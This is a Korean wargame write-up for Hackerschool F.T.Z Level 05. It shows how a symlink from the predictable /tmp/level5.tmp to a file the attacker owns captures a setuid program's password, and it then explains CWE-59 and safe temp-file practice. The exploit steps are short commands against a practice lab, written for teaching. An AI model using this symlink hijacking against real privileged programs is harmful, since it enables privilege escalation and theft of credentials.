---
title: "[F.T.Z] Level 05. The Temp File That Wasn't Yours"
description: "프로그램이 잠깐 만들었다 지우는 '임시 파일'을 노리는 F.T.Z Level 05! /usr/bin/level5는 늘 똑같은 이름의 /tmp/level5.tmp에 비밀번호를 적습니다. 이 뻔한 이름과 심볼릭 링크를 이용해 비번을 내 파일로 가로채는 방법, 그리고 2022년 우분투를 뒤흔든 심볼릭 링크 공격 이야기까지."
date: 2026-12-28
category: WarGame
subcategory: F.T.Z
tags: [FTZ, HackerSchool, Linux, Security]
---

<div class="notice">

안녕하세요! 🙋‍♂️ C0D3_S 입니다! <br>
지난 [Level 04](/blog/ftz-level-04/)에서는 누군가 심어둔 xinetd 백도어를 이용해 `level5`가 되었죠. <br>
이번 Level 05는 눈 깜짝할 사이에 **생겼다 사라지는 임시 파일**이 주인공입니다. 분명 프로그램이 만들었다 바로 지워버리는데, 어떻게 그 틈을 노릴까요? 🕳️

</div>

<p align="center"><img src="https://lh3.googleusercontent.com/d/12aZlZbaYdk77HWr_kK-JXAw7ga4PeNZR" alt="level_map"></p>

## 0x01. The Hint

> 이번에도 힌트는 짧고 굵게 📄

`level5`로 접속해서 힌트를 읽으면 이렇게 나옵니다.

```
[level5@ftz level5]$ cat hint

/usr/bin/level5 프로그램은 /tmp 디렉토리에
level5.tmp 라는 이름의 임시파일을 생성한다.

이를 이용하여 level6의 권한을 얻어라.
```

`/usr/bin/level5`라는 프로그램이 `/tmp/level5.tmp`라는 **임시 파일**을 만든다고 하네요. 이걸 이용해서 `level6`가 되라고 합니다. 먼저 이 프로그램이 정확히 뭘 하는지 뜯어봅시다. 🔍

## 0x02. What Does level5 Do?

> 임시 파일을 만들고… 바로 지운다? 🤔

`/usr/bin/level5`의 동작을 정리하면 이렇습니다. (실제 바이너리를 분석한 내용이에요.)

<p align="center"><img src="https://lh3.googleusercontent.com/d/1wuK_3TGaw8yG1JTk6u48x5CzIUiylX9l" alt="level5_logic"></p>

```c
// /usr/bin/level5 (setuid → level6 권한으로 실행)
int fd = creat("/tmp/level5.tmp", 0600);   // ① 늘 똑같은 이름으로 파일 생성
write(fd, "next password : ...");          // ② level6 비밀번호를 기록
close(fd);
remove("/tmp/level5.tmp");                  // ③ 그 이름을 삭제
```

순서대로 보면,

1. `creat`로 `/tmp/level5.tmp` 파일을 만들고 (이 프로그램은 setuid라서 **`level6` 권한**으로 실행돼요)
2. 그 안에 `level6`의 비밀번호를 적고
3. 곧바로 `remove`로 **지워버립니다**.

"만들자마자 지우는데 어떻게 읽어?" 싶죠? 바로 여기에 **두 가지 허점**이 숨어 있습니다. 🕵️

### 0x02 - 1. The Two Weaknesses

- **이름이 뻔하다** 👉 파일 이름이 매번 `/tmp/level5.tmp`로 똑같아요. `/tmp`는 누구나 쓸 수 있는 공용 폴더라, 나(`level4`가 아니라 지금은 `level5`)도 그 자리에 미리 뭔가를 만들어 둘 수 있습니다.
- **링크를 그대로 따라간다** 👉 `creat`은 그 이름이 **심볼릭 링크**(바로가기)면 링크가 **가리키는 진짜 파일**에 씁니다. 그리고 `remove`는 **그 "이름(링크)"만** 지우지, 링크가 가리키던 진짜 파일은 건드리지 않아요.

이 둘을 합치면? 내가 미리 **내 파일**을 만들어 두고, `/tmp/level5.tmp`를 **그 파일로 가는 링크**로 걸어두면 됩니다. 😎

## 0x03. Hijacking with a Symlink

> 비밀번호를 내 파일로 받아내기 🪝

<p align="center"><img src="https://lh3.googleusercontent.com/d/113NvyEECTVVhT1R9nLWIa9QscCyyBd0o" alt="symlink_attack"></p>

작전은 세 단계입니다.

**① 내가 읽을 수 있는 내 파일을 먼저 만든다.**

```
[level5@ftz level5]$ cd /tmp
[level5@ftz tmp]$ touch /tmp/out
```

`/tmp/out`은 내가 만들었으니 **내 소유 · 내가 읽을 수 있는** 빈 파일이에요.

**② 프로그램이 쓸 뻔한 이름을 내 파일로 링크한다.**

```
[level5@ftz tmp]$ ln -s /tmp/out /tmp/level5.tmp
```

이제 `/tmp/level5.tmp`는 `/tmp/out`을 가리키는 **바로가기**가 되었습니다.

**③ level5를 실행한다.**

```
[level5@ftz tmp]$ /usr/bin/level5
[level5@ftz tmp]$ cat /tmp/out

next password : **** *** ****
```

`level5`가 `creat("/tmp/level5.tmp")`를 하는 순간, 링크를 따라가서 **내 파일** `/tmp/out`에 비밀번호를 적습니다. 그리고 `remove`는 **링크(이름)만** 지우니까, `/tmp/out`은 비밀번호를 담은 채 **그대로 남아요**. 🎉

중요한 포인트 하나 👉 `/tmp/out`을 **미리 내가 만들어 둔 것**이 핵심입니다. 그래야 그 파일이 **내 소유**라서 내가 읽을 수 있거든요. (프로그램이 새로 만든 파일이었다면 `level6` 소유 · `0600` 권한이라 내가 못 읽어요.) 그래서 `cat /tmp/out`으로 `level6`의 비밀번호를 손에 넣습니다! (이번에도 가려뒀어요 😉)

<div class="notice warning">

🔐 **보안 한 스푼!** <br>
이 레벨의 교훈은 **뻔한 이름의 임시 파일 + 링크 따라가기**가 만나면 위험하다는 거예요. 공격자가 그 자리에 **바로가기**를 미리 깔아두면, 권한 높은 프로그램이 **엉뚱한 파일**에 쓰도록 속일 수 있거든요. 이걸 보안 용어로 **심볼릭 링크 공격**(Link Following, CWE-59)이라고 합니다 [1]. <br><br>
옛날이야기 같지만 2022년에도 똑같은 일이 있었어요. 보안 업체 Qualys가 우분투에 기본 설치된 프로그램들의 **작은 허점 세 개**를 엮었는데, 그중 하나가 바로 이 **심볼릭 링크 공격**이었습니다. 이걸 조합해서 일반 사용자가 **기본 설정 우분투 서버에서 root(관리자) 권한**까지 차지할 수 있었죠 (`CVE-2022-3328` 외) [2]. 작은 틈 하나가 결국 시스템 전체를 내준 겁니다. 😮‍💨 <br><br>
👉 그래서 임시 파일은 **아무나 예측할 수 없는 이름**으로, **덮어쓰기를 막으면서(`O_CREAT | O_EXCL`)** 안전하게 만들어야 해요. C에서는 `mkstemp()`가 바로 그 역할을 합니다. 그리고 권한 높은 프로그램은 파일을 열 때 **링크를 따라가지 않도록(`O_NOFOLLOW`)** 조심해야 하고요. 🛡️

</div>

## 0x04. Conclusion

이번 포스팅에서는 F.T.Z의 다섯 번째 계단을 올라갔습니다! 정리하면 다음과 같습니다.

- `/usr/bin/level5`는 **늘 똑같은 이름** `/tmp/level5.tmp`에 비밀번호를 적고 바로 지운다! 📄
- `/tmp`는 공용 폴더라, 내가 그 자리에 **미리 뭔가를 깔아둘 수** 있다! 🕳️
- 내 파일 `/tmp/out`을 만들고 → `/tmp/level5.tmp`를 **그 파일로 링크**한다! 🔗
- `level5` 실행 → 비번이 **내 파일**에 써지고, 링크(이름)만 지워져서 내 파일은 남는다! 🔑
- 임시 파일은 **예측 불가능한 이름 + `O_EXCL` + 링크 안 따라가기**로 안전하게! (CWE-59) 🚨

다섯 번째 계단까지 함께 올라와주셔서 감사합니다. 박수!!! (짝짝짝!!!)

<p align="center"><img src="https://lh3.googleusercontent.com/d/1wMdECl2epQkAKn7VmYlB0OcRTdWkh4CX" alt="clapping_01"></p>

다음 포스팅에서는 `level6`으로 들어가 보겠습니다. 이번엔 조금 분위기가 다른, **오래된 텔넷(telnet) 메뉴** 화면이 기다리고 있다고 하네요. 메뉴 사이를 빠져나가는 방법, 다음 편에서 함께 찾아봐요! ╰(*°▽°*)╯

<p align="center"><img src="https://lh3.googleusercontent.com/d/1gm2wHCGtNm8CJTbpoF77oRdeRsgutonj" alt="bye_bye_01"></p>

## 0x05. References

<div class="references">

[1] MITRE, "CWE-59: Improper Link Resolution Before File Access ('Link Following')," *Common Weakness Enumeration*. [Online]. Available: https://cwe.mitre.org/data/definitions/59.html<br>
[2] Qualys Threat Research Unit, "Security Advisory — snap-confine must_mkdir_and_open_with_perms() Race Condition (CVE-2022-3328)," 2022. [Online]. Available: https://blog.qualys.com/vulnerabilities-threat-research/2022/11/30/race-condition-in-snap-confines-must_mkdir_and_open_with_perms-cve-2022-3328<br>

</div>
